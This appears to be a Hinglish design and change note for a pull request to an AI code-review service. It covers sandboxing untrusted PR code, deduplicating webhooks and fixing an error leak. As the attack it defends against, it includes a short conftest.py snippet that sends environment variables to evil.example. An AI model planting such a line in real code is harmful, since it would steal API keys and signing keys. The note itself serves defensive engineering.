# Sandboxed PR code + idempotent webhooks

**Date:** 2026-12-24
**Status:** in review ([PR #16](https://github.com/sachin-11/ai-code-reviewer/pull/16)), not yet merged or deployed
**Areas:** `agent/` (verify, tools), `service/` (webhook, queue, jobs)

Is change me teen production issues fix hue:

1. **PR ka code worker ke secrets ke saath chalta tha.** Ye sabse bada security hole tha.
2. **Same webhook dobara aane pe duplicate review banta tha.**
3. **503 error response me internal error text leak hota tha.**

---

## 1. Sandboxed PR code

### Problem kya tha
`verify` node patch check karne ke liye repo ke tests chalata hai (`pytest`, `npm test`)
aur eslint bhi chalata hai. Agent ka `run_tests` tool bhi pytest chalata hai. Teeno
**PR author ka code execute karte hain**:

- `pytest` PR ka `conftest.py` aur test files import karta hai
- eslint repo ka config load karta hai, jo khud JavaScript hai
- `npm test` wahi chalata hai jo `package.json` me likha hai

Ye sab worker ke andar chalta tha aur worker ke saare env vars inherit karta tha:
`ANTHROPIC_API_KEY`, `OPENAI_API_KEY`, `GITHUB_APP_PRIVATE_KEY`, `DATABASE_URL`.

Matlab koi bhi PR khol ke `conftest.py` me ye daal deta:

```python
import os, urllib.request
urllib.request.urlopen("https://evil.example/?" + str(os.environ))
```

to saare secrets chale jaate. GitHub App ki private key sabse khatarnak hai, kyunki wo
sirf ek repo nahi, App ke **har installation** pe kaam karti hai.

CI mode pe ye problem nahi thi, kyunki GitHub Actions `pull_request` trigger pe fork
PRs ko secrets deta hi nahi, aur runner har run ke baad hata diya jaata hai.

### Solution
Naya module **`agent/sandbox.py`**. Repo ka code chalane wali har command ab isi se jaati
hai. `SANDBOX_MODE` env var decide karta hai ki code kaise chalega:

| Mode | Code kahan chalta hai | Hosted mode me kiske liye |
|---|---|---|
| `docker` | Throwaway container me: `--network none`, read-only root, read-only checkout mount, koi env var nahi, `--cap-drop ALL`, `no-new-privileges`, non-root user, memory/CPU/pids limit. Timeout pe container `docker rm -f` se hata diya jaata hai | Har PR |
| `local` (default) | Worker pe hi, lekin scrubbed env ke saath: sirf `PATH`, `HOME`, `TEMP` jaise variables jaate hain, koi secret nahi | Sirf repo ki apni branch se aaye PR, jiska author `OWNER`, `MEMBER` ya `COLLABORATOR` ho |
| `off` | Kahin nahi | Kisi ke liye nahi |

Kuch design decisions:

- **Unknown mode `off` maana jaata hai (fail closed).** `SANDBOX_MODE=dokcer` jaisi typo galti se unsafe mode nahi chalayegi.
- **`local` mode isolation nahi hai, sirf defense in depth hai.** Child process ke paas network aur worker user ki files ki access rehti hai. Isliye hosted mode me untrusted authors ka code `local` me nahi chalta.
- **Trust rule ke liye info webhook se aati hai.** `author_association` aur `is_fork` webhook payload se nikalte hain (`service/webhooks/events.py`). Agar ye fields missing hon (jaise purana queued job), to PR untrusted maana jaata hai.
- **ruff aur flake8 hamesha local chalte hain.** Ye files sirf padhte hain, execute nahi karte. Phir bhi scrubbed env ke saath chalte hain.
- **flake8 `--isolated` ke saath chalta hai.** Repo ke `setup.cfg`, `tox.ini` ya `.flake8` me `[flake8:local-plugins]` section ho, to flake8 PR ka Python module import karke chala deta. `--isolated` repo ke config files ignore karta hai. Ye gap PR #16 pe khud AI reviewer ne pakda tha.
- **Skip hua check chupaaya nahi jaata.** `Patch.verify_skipped` me record hota hai, aur fix PR me dikhta hai: *"checked by: ruff; not run for this PR's code: tests"*.
- **Docker exit code 125** ka matlab hai container start hi nahi hua (image ya daemon missing). Ise test failure nahi, "could not run" maana jaata hai.

### Trust ka decision kahan hota hai
`service/jobs.py` → `_may_execute_pr_code(payload)`:

```
SANDBOX_MODE=off     → False
SANDBOX_MODE=docker  → True  (isolated hai, sab safe)
SANDBOX_MODE=local   → is_fork == False AND author_association in {OWNER, MEMBER, COLLABORATOR}
```

Iska result `AgentState.allow_code_execution` me jaata hai. `verify_node` aur `run_tests`
tool dono isko check karte hain. CI mode me ye default `True` rehta hai.

### Docker mode enable karna
```bash
docker build -t ai-reviewer-sandbox:latest sandbox/
# worker env:
SANDBOX_MODE=docker
```

Agar worker khud container me chal raha hai aur host ka `/var/run/docker.sock` use karta
hai, to checkout ka path host aur worker dono me same hona chahiye. Iske liye
`TMPDIR=/srv/ai-review` set karo aur `/srv/ai-review:/srv/ai-review` mount karo, kyunki
bind mount ka path host pe resolve hota hai.

**Railway pe Docker daemon nahi hota**, isliye wahan `local` mode aur trusted-author rule hi chalega.

---

## 2. Idempotent webhooks

### Problem kya tha
GitHub timeout ya 5xx pe webhook dobara bhejta hai, aur log settings page se manually bhi
"Redeliver" kar sakte hain. Har dobara aaye webhook se ek aur full review hota tha, yaani
duplicate comments, double LLM cost, aur ek aur fix PR.

### Solution
Har GitHub webhook ke saath ek unique `X-GitHub-Delivery` header aata hai. Router ab:

1. Is id ko Redis me `SET ai-review:delivery:<id> 1 NX EX 86400` se claim karta hai. Ye atomic hai, to do API replicas ek saath same delivery paayein to bhi sirf ek hi jeetega.
2. Agar id pehle se claimed hai, to job queue me nahi daalta aur `200 {"status": "duplicate"}` deta hai.
3. Agar job queue me nahi ja paaya, to claim wapas hata deta hai (`release_delivery`), taaki GitHub ka retry kaam kare.
4. Agar Redis claim hi fail ho jaaye, to request aage badhne deta hai (fail open). Lost review se duplicate review behtar hai, aur Redis sach me down hoga to enqueue waise bhi fail ho jaayega.

`InMemoryJobQueue` (local dev) me bhi same logic hai, TTL ke saath.

---

## 3. Error leak fix

Pehle enqueue fail hone pe response tha `503 {"detail": "failed to enqueue job: <exception>"}`.
Exception me Redis URL ho sakta tha, password ke saath. Ab response sirf
`"failed to enqueue job"` bolta hai, aur poori detail `logger.exception` se log me jaati hai.

---

## Files

| File | Change |
|---|---|
| `agent/sandbox.py` | **Naya.** Modes, scrubbed env, docker command, path mapping, timeout cleanup, `.git` hidden |
| `agent/git_auth.py` | **Naya.** Token sirf git process ke env me, credential helper ke through |
| `service/workspace.py` | Clone URL me token nahi |
| `sandbox/Dockerfile` | **Naya.** Sandbox image: python 3.12 + pytest + pytest-timeout + node + eslint 9 |
| `agent/nodes/verify.py` | pytest, eslint aur npm sandbox se chalte hain. `may_execute` flag aur `verify_skipped` |
| `agent/tools/agent_tools.py` | `run_tests` sandbox se chalta hai aur `allow_code_execution` maanta hai |
| `agent/nodes/agentic_analyze.py` | Trust flag tool dispatch tak pahunchata hai |
| `agent/schemas.py` | `Patch.verify_skipped`, `AgentState.allow_code_execution` |
| `agent/github_client.py` | Fix PR body me skipped checks dikhte hain. Push `git_auth` se token leta hai |
| `service/webhooks/events.py` | `author_association`, `is_fork` |
| `service/jobs.py` | `_may_execute_pr_code` trust policy |
| `service/webhooks/router.py` | Delivery dedupe, 503 leak fix |
| `service/queue/base.py`, `redis_queue.py` | `claim_delivery` / `release_delivery` |
| `README.md`, `.env.example` | "Running PR code safely" section, naye env vars |

## Naye env vars

| Variable | Default | Matlab |
|---|---|---|
| `SANDBOX_MODE` | `local` | `docker` / `local` / `off` |
| `SANDBOX_IMAGE` | `ai-reviewer-sandbox:latest` | Docker mode ki image |
| `SANDBOX_MEMORY` / `SANDBOX_CPUS` / `SANDBOX_PIDS_LIMIT` | `1g` / `1` / `256` | Container limits |

Kuch bhi set karna zaroori nahi. Bina kuch set kiye `local` mode chalega.

---

## Testing

- **188 tests pass.** Naye tests:
  - `tests/agent/test_sandbox.py`: real child process me secrets nahi dikhte, docker command ke flags, path mapping, timeout pe container cleanup, exit 125, unknown mode
  - `tests/agent/nodes/test_verify.py`: untrusted PR pe tests skip hote hain, `SANDBOX_MODE=off`
  - `tests/service/test_jobs.py`: trust policy ke saare cases
  - `tests/service/test_events.py`: fork detection
  - `tests/service/test_main.py`: duplicate delivery, retry after failed enqueue, password leak nahi hota
- **Real Docker me manual check:** ek malicious `conftest.py` ne secrets padhne, `1.1.1.1:80` se connect karne aur `/workspace` me likhne ki koshish ki:
  ```
  ENV_HAS_SECRET False
  NET_BLOCKED OSError
  WS_READONLY
  UID 65534
  ```
  Verify ne sahi patch (`if n else 0`) pass kiya aur todne wala patch reject kiya ("newly failing: test_calc.py::test_avg").
- **Real Redis pe check:** `claim_delivery` pehli baar `True`, dobara `False`, TTL 86400, aur release ke baad phir `True`.

---

## AI review on PR #16

Is PR pe project ke apne AI reviewer ne 3 findings diye. Teeno sahi the aur fix kiye.
Pehle do GitHub Actions (CI mode) ke review se aaye, teesra Railway pe chal rahi hosted
service (`ai-code-reviewer-sachin[bot]`) se.

| Severity | Finding | Fix |
|---|---|---|
| High · security | flake8 `[flake8:local-plugins]` se PR ka code worker pe, sandbox ke bahar chala sakta tha | `flake8 --isolated` |
| Low · bug | Timeout ke baad `docker rm -f` fail ho to exception poore review ko gira deta | Cleanup try/except me, error log hota hai |
| High · security | Clone URL me token tha (`x-access-token:<token>@github.com`), git use `.git/config` me save karta hai, aur sandbox poora workspace mount karta tha. PR ka test token padh ke output me print kar sakta tha, jo `run_tests` se LLM tak jaata | Neeche dekho |

**Token fix ke do hisse hain:**
- **`agent/git_auth.py` (naya):** clone aur fix-PR push me token ab sirf us ek git process ke env (`AI_REVIEW_GIT_TOKEN`) me jaata hai. Ek inline credential helper use git ko deta hai. URL, command line aur disk pe token kahin nahi hota. GitHub Actions me `actions/checkout` ka saved header pehle hi auth kar deta hai, to helper chalta hi nahi aur duplicate `Authorization` header ka risk nahi.
- **Docker sandbox me `/workspace/.git` ke upar khaali tmpfs.** Ye defense in depth hai, kyunki CI checkout ki `.git/config` me bhi token hota hai.

Real checks: is repo ka asli clone kiya, `.git/config` me sirf `https://github.com/sachin-11/ai-code-reviewer.git` tha. Container ke andar `/workspace/.git` khaali tha, aur planted `extraheader` secret nahi dikha. Helper ka output real `git credential fill` se test hota hai.

**Abhi verify nahi hua:** hosted service ka asli fix-PR push naye helper ke saath. Ye tab confirm hoga jab deploy ke baad hosted service pehla fix PR kholegi.

Real flake8 7 se check kiya: repo me `setup.cfg` ke `[flake8:local-plugins]` se ek plugin
register kiya jo load hote hi `PWNED` file banata hai. Bina `--isolated` ke file ban gayi,
`--isolated` ke saath nahi bani.

Interview ke liye achha example hai: reviewer ne apne hi sandbox change me security gap pakda.

---

## Deploy notes (Railway)

- **Koi env change zaroori nahi.** Default `local` mode chalega.
- **Behaviour change:** fork PRs aur bahar ke authors ke tests aur eslint ab skip honge. Unke patches sirf ruff se check honge, aur fix PR me ye likha aayega. Aapke apne PRs pehle jaise chalenge.
- **Dedupe ke liye API service me `REDIS_URL` set hona chahiye.** Queue ke liye ye pehle se set hai.

## Aage kya karna baaki hai

- **`tests/service/test_redis_queue.py` ka khatra.** Ye test `localhost:6390` pe jo bhi Redis mile usse connect karke saari `rq:*` keys delete kar deta hai. Ise apna dedicated port ya queue name do.
- **Superseded reviews.** Publish se pehle check karo ki `head_sha` abhi bhi PR ka latest commit hai.
- **Health check.** `/ready` endpoint banao jo DB aur Redis dono ko ping kare.

---

## Interview angle

**Q: AI agent untrusted code chalata hai. Isko safe kaise banaya?**
A: Verify step PR ke tests chalata hai, aur pytest PR ka `conftest.py` import karta hai.
Matlab PR author ka code worker me chalta, API keys aur GitHub App ki private key ke
saath. Maine ek sandbox layer banayi. Docker mode me code ek container me chalta hai:
network band, filesystem read-only, koi env var nahi, saari capabilities drop. Jahan
Docker nahi hai, jaise Railway, wahan env scrub hota hai aur sirf repo collaborators ke
PRs ka code chalta hai. Unknown config pe system fail closed hota hai. Aur jo check skip
hua, wo fix PR me saaf likha jaata hai, chupaaya nahi jaata.

**Q: Webhook retries handle kaise kiye?**
A: Har GitHub delivery ke `X-GitHub-Delivery` id ko Redis me `SET NX EX` se atomic claim
kiya, to multiple replicas me bhi exactly-once enqueue hota hai. Enqueue fail ho to claim
release kar diya, taaki retry kaam kare. Claim step pe fail open rakha, kyunki duplicate
review lost review se behtar hai.
